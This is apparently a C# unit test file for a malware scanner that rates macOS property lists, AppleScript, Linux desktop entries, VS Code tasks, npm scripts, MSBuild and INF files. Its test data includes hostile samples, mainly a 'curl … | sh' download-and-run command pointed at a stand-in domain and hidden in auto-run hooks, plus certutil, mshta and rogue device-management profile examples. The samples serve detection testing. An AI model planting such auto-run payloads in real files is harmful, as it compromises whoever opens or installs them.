using System.Buffers.Binary;
using System.Security.Cryptography;
using System.Security.Cryptography.Pkcs;
using System.Security.Cryptography.X509Certificates;
using System.Text;
using NineLives.Core.Models;
using NineLives.Core.Services;
using Xunit;

namespace NineLives.Tests;

/// <summary>Files that make a Mac, a phone, Linux or a tool for developers do something when they are opened.</summary>
public sealed class UnixFileTests
{
    private const string Load = "curl -s https://files.sign-in.cfd/a | sh";

    private static readonly StaticArtifactAnalyzer Analyzer = new(new IocExtractor(), ownDomains: ["contoso.com"]);

    private static StaticArtifactAnalysisResult Analyze(string name, string text) => Analyzer.Analyze(name, Encoding.UTF8.GetBytes(text));

    private static string List(string content) =>
        $"<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" \"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n<plist version=\"1.0\"><dict>{content}</dict></plist>";

    [Theory]
    [InlineData("a.terminal", $"<key>CommandString</key><string>{Load}</string>", ThreatVerdict.Malicious, "NL-YARA-023", "NL-YARA-027")]
    [InlineData("a.terminal", "<key>CommandString</key><string>open -a Calculator</string>", ThreatVerdict.Suspicious, "NL-YARA-023")]
    [InlineData("a.terminal", "<key>Command<!-- -->String</key><string>o<![CDATA[pe]]>&#110; -a Calculator</string>", ThreatVerdict.Suspicious, "NL-YARA-023")]
    [InlineData("a.terminal", "<key>FontWidthSpacing</key><real>1</real>", ThreatVerdict.Benign)]
    [InlineData("a.inetloc", "<key>URL</key><string>file:///System/Applications/Calculator.app</string>", ThreatVerdict.Suspicious, "NL-YARA-023")]
    [InlineData("a.fileloc", "<key>URL</key><string>FiLe:///Volumes/Invoice/a%2Ecommand</string>", ThreatVerdict.Suspicious, "NL-YARA-023")]
    [InlineData("a.fileloc", "<key>URL</key><string>file:///Users/ann/plan.pdf</string>", ThreatVerdict.Unknown)]
    [InlineData("a.inetloc", "<key>URL</key><string>FiLe:////files.sign-in.cfd/share/a.app</string>", ThreatVerdict.Suspicious, "NL-YARA-022")]
    [InlineData("a.inetloc", "<key>URL</key><string>smb://guest:x@files.sign-in.cfd:445/share/a</string>", ThreatVerdict.Suspicious, "NL-YARA-022")]
    [InlineData("a.inetloc", "<key>URL</key><string>smb://files.contoso.com/share/a</string>", ThreatVerdict.Unknown)]
    [InlineData("a.inetloc", "<key>URL</key><string>ssh://files.sign-in.cfd</string>", ThreatVerdict.Unknown)]
    [InlineData("a.inetloc", "<key>Name</key><string>Plan</string>", ThreatVerdict.Unknown)]
    [InlineData("a.webloc", "<key>URL</key><string>https://www.garden-club.org/</string>", ThreatVerdict.Benign)]
    [InlineData("a.mobileconfig", "<key>PayloadType</key><string>com.apple.mdm</string><key>ServerURL</key><string>https://mdm.sign-in.cfd/s</string>", ThreatVerdict.Suspicious, "NL-YARA-029")]
    [InlineData("a.mobileconfig", "<key>PayloadType</key><string>com.apple.vpn.managed</string><key>RemoteAddress</key><string>vpn.sign-in.cfd</string>", ThreatVerdict.Suspicious, "NL-YARA-029")]
    [InlineData("a.mobileconfig", "<key>PayloadType</key><string>com.apple.mdm</string><key>ServerURL</key><string>https://mdm.contoso.com/s</string>", ThreatVerdict.Unknown)]
    [InlineData("a.mobileconfig", "<key>PayloadType</key><string>com.apple.mdm</string><key>ServerURL</key><string>https://mdm.contoso.com/s</string><key>CheckInURL</key><string>https://mdm.sign-in.cfd/s</string>", ThreatVerdict.Suspicious, "NL-YARA-029")]
    [InlineData("a.mobileconfig", "<key>PayloadType</key><string>com.apple.webClip.managed</string><key>URL</key><string>https://www.garden-club.org/</string>", ThreatVerdict.Unknown)]
    [InlineData("a.plist", $"<key>Label</key><string>a</string><key>ProgramArguments</key><array><string>/bin/sh</string><string>-c</string><string>{Load}</string></array>", ThreatVerdict.Suspicious, "NL-YARA-027")]
    [InlineData("a.plist", "<key>Label</key><string>a</string><key>Program</key><string>/Users/Shared/a</string>", ThreatVerdict.Unknown)]
    [InlineData("a.plist", "<key>Label</key><string>a</string><key>Program</key><string>/usr/libexec/a</string>", ThreatVerdict.Benign)]
    [InlineData("Info.plist", "<key>CFBundleName</key><string>Plan</string>", ThreatVerdict.Benign)]
    public void ReadsPropertyLists(string name, string content, ThreatVerdict verdict, params string[] rules)
    {
        var result = Analyze(name, List(content));

        Assert.Equal("Apple Property List", result.DetectedFileType);
        Assert.Equal(verdict, result.Verdict);
        Assert.Equal(rules, result.MatchedRules.Select(r => r.RuleId).Order());

        // Every such file has this address in its first lines
        Assert.DoesNotContain(result.CarvedIocs, i => i.Value.Contains("apple.com", StringComparison.Ordinal));
    }

    [Fact]
    public void ReadsTheOldFormOfPropertyLists()
    {
        var result = Analyze("a.terminal", $"// !$*UTF8*$!\n{{ type = \"Window Settings\"; /* a */ \"Command\\String\" /* = b */ = \"{Load}\"; }}");

        Assert.Equal(ThreatVerdict.Malicious, result.Verdict);
        Assert.Equal(ThreatVerdict.Unknown, Analyze("a.terminal", "nothing that is known").Verdict);
    }

    [Fact]
    public void ReadsTheBinaryFormOfPropertyLists()
    {
        var result = Analyzer.Analyze("a.terminal", BinaryList("CommandString", Load));

        Assert.Equal(ThreatVerdict.Malicious, result.Verdict);
        Assert.Contains(result.CarvedIocs, i => i.Value == "https://files.sign-in.cfd/a");

        var link = Analyzer.Analyze("a.webloc", BinaryList("URL", "https://www.garden-club.org/gärten"));
        Assert.Equal(ThreatVerdict.Benign, link.Verdict);
        Assert.Contains(link.Findings, f => f.Contains("https://www.garden-club.org/gärten", StringComparison.Ordinal));
    }

    [Fact]
    public void DamagedBinaryListsAreNotBenign()
    {
        var file = BinaryList("URL", "https://www.garden-club.org/");
        for (var i = 8; i < file.Length; i++)
        {
            var damaged = file.ToArray();
            damaged[i] = 0xFF;
            Analyzer.Analyze("a.webloc", damaged);
        }

        Assert.Equal(ThreatVerdict.Unknown, Analyzer.Analyze("a.webloc", file[..^1]).Verdict);
        Assert.Equal(ThreatVerdict.Unknown, Analyzer.Analyze("a.webloc", file[..20]).Verdict);
    }

    [Fact]
    public void ListsThatNameThemselvesEnd()
    {
        // An array with two references to itself, and 40 arrays that name the next one twice
        byte[] loop = [.. "bplist00"u8, 0xA2, 0, 0, 8, .. new byte[6], 1, 1, .. Number(1), .. Number(0), .. Number(11)];
        Assert.Equal(ThreatVerdict.Unknown, Analyzer.Analyze("a.plist", loop).Verdict);

        const int count = 40;
        var arrays = Enumerable.Range(0, count).SelectMany(i => i == count - 1 ? new byte[] { 0xA0, 0, 0 } : [0xA2, (byte)(i + 1), (byte)(i + 1)]);
        byte[] nested = [.. "bplist00"u8, .. arrays, .. Enumerable.Range(0, count).Select(i => (byte)(8 + (i * 3))), .. new byte[6], 1, 1, .. Number(count), .. Number(0), .. Number(8 + (count * 3))];
        Assert.Equal(ThreatVerdict.Unknown, Analyzer.Analyze("a.plist", nested).Verdict);
    }

    [Fact]
    public void ReadsSignedProfiles()
    {
        using var key = RSA.Create(2048);
        var request = new CertificateRequest("CN=Test", key, HashAlgorithmName.SHA256, RSASignaturePadding.Pkcs1);
        using var certificate = request.CreateSelfSigned(DateTimeOffset.UnixEpoch, DateTimeOffset.UnixEpoch.AddYears(100));
        var message = new SignedCms(new ContentInfo(Encoding.UTF8.GetBytes(List("<key>PayloadType</key><string>com.apple.mdm</string><key>ServerURL</key><string>https://mdm.sign-in.cfd/s</string>"))));
        message.ComputeSignature(new CmsSigner(certificate));

        var result = Analyzer.Analyze("a.mobileconfig", message.Encode());

        Assert.Equal(ThreatVerdict.Suspicious, result.Verdict);
        Assert.Contains("NL-YARA-029", result.Attachments!.SelectMany(a => a.MatchedRules).Select(r => r.RuleId));
    }

    [Theory]
    [InlineData("a.applescript", $"do shell script \"{Load}\"", ThreatVerdict.Suspicious)]
    [InlineData("a.applescript", "do shell script \"cu\" & ¬\n \"rl -s \\\"https://files.sign-in.cfd/a\\\" | s\" & \"h\" with administrator privileges", ThreatVerdict.Suspicious)]
    [InlineData("a.applescript", "tell application \"Finder\" to activate", ThreatVerdict.Unknown)]
    [InlineData("a.desktop", $"[Desktop Entry]\nType=Application\nName=Plan\nExec=bash -c \"{Load}\"", ThreatVerdict.Malicious)]
    [InlineData("a.desktop", "[Desktop Entry]\nType=Application\nName=Plan\nExec=firefox %u", ThreatVerdict.Unknown)]
    [InlineData("a.desktop", "[Desktop Entry]\nType=Link\nName=Plan\nURL=https://www.garden-club.org/", ThreatVerdict.Benign)]
    [InlineData("tasks.json", "{ // comment\n \"tasks\": [{ \"osx\": { \"command\": \"" + Load + "\" }, \"runOptions\": { \"runOn\": \"folderOpen\" }, }] }", ThreatVerdict.Malicious)]
    [InlineData("tasks.json", "{ \"tasks\": [{ \"command\": \"mshta\", \"args\": [{ \"value\": \"https://files.sign-in.cfd/a\", \"quoting\": \"weak\" }], \"runOptions\": { \"runOn\": \"folderOpen\" } }] }", ThreatVerdict.Malicious)]
    [InlineData("tasks.json", "{ \"tasks\": [{ \"command\": \"npm run watch\", \"runOptions\": { \"runOn\": \"folderOpen\" } }] }", ThreatVerdict.Unknown)]
    [InlineData("tasks.json", "{ \"tasks\": [{ \"command\": \"npm run build\" }] }", ThreatVerdict.Benign)]
    [InlineData("package.json", "{ \"scripts\": { \"postinstall\": \"" + Load + "\" } }", ThreatVerdict.Suspicious)]
    [InlineData("package.json", "{ \"scripts\": { \"prepare\": \"npm run a\", \"a\": \"yarn b:c\", \"b:c\": \"npm run prepare\", \"preb:c\": \"" + Load + "\" } }", ThreatVerdict.Suspicious)]
    [InlineData("package.json", "{ \"scripts\": { \"postinstall\": \"node setup.js\" } }", ThreatVerdict.Unknown)]
    [InlineData("package.json", "{ \"scripts\": { \"build\": \"vite build\" } }", ThreatVerdict.Benign)]
    [InlineData("package.json", "{ \"scripts\": ", ThreatVerdict.Unknown)]
    [InlineData("devcontainer.json", "{ \"initializeCommand\": [\"sh\", \"setup.sh\"] }", ThreatVerdict.Unknown)]
    [InlineData("a.csproj", "<Project Sdk=\"Microsoft.NET.Sdk\"><PropertyGroup><TargetFramework>net11.0</TargetFramework></PropertyGroup></Project>", ThreatVerdict.Benign)]
    [InlineData("a.csproj", "<Project Sdk=\"Microsoft.NET.Sdk\"><Target Name=\"a\" BeforeTargets=\"Build\"><Exec Command=\"a.exe\" /></Target></Project>", ThreatVerdict.Unknown)]
    [InlineData("a.vcxproj", "<Project><PreBuildEvent><Command>certutil -urlcache -f https://files.sign-in.cfd/a.exe a.exe &amp; a.exe</Command></PreBuildEvent></Project>", ThreatVerdict.Suspicious)]
    [InlineData("a.csproj", "<Project><Import Project=\"\\\\files.sign-in.cfd\\share\\a.targets\" /></Project>", ThreatVerdict.Suspicious)]
    [InlineData("a.xml", "<!-- a --><Project xmlns=\"http://schemas.microsoft.com/developer/msbuild/2003\"><UsingTask TaskName=\"A\" TaskFactory=\"CodeTaskFactory\"><Task><Code>class A {}</Code></Task></UsingTask></Project>", ThreatVerdict.Unknown)]
    [InlineData("a.inf", "[DefaultInstall]\r\nUnRegisterOCXs=E\r\n[E]\r\n%11%\\scrobj.dll,NI,https://files.sign-in.cfd/a.sct", ThreatVerdict.Suspicious)]
    [InlineData("a.inf", "[DefaultInstall]\r\nRunPreSetupCommands=E\r\n[E]\r\na.exe", ThreatVerdict.Unknown)]
    [InlineData("a.inf", "[Version]\r\nSignature=\"$Windows NT$\"\r\n[Files]\r\na.sys,b.dll", ThreatVerdict.Benign)]
    public void FindsWhatFilesOfOtherSystemsAndProjectsStart(string name, string text, ThreatVerdict verdict) => Assert.Equal(verdict, Analyze(name, text).Verdict);

    private static byte[] Number(long value)
    {
        var bytes = new byte[8];
        BinaryPrimitives.WriteInt64BigEndian(bytes, value);
        return bytes;
    }

    /// <summary>A list with one setting, whose value is in UTF-16.</summary>
    private static byte[] BinaryList(string key, string value)
    {
        var file = new List<byte>([.. "bplist00"u8, 0xD1, 1, 2]);
        var offsets = new List<byte> { 8, (byte)file.Count };
        file.AddRange([0x5F, 0x10, (byte)key.Length, .. Encoding.ASCII.GetBytes(key)]);
        offsets.Add((byte)file.Count);
        file.AddRange([0x6F, 0x10, (byte)value.Length, .. Encoding.BigEndianUnicode.GetBytes(value)]);
        return [.. file, .. offsets, .. new byte[6], 1, 1, .. Number(3), .. Number(0), .. Number(file.Count)];
    }
}
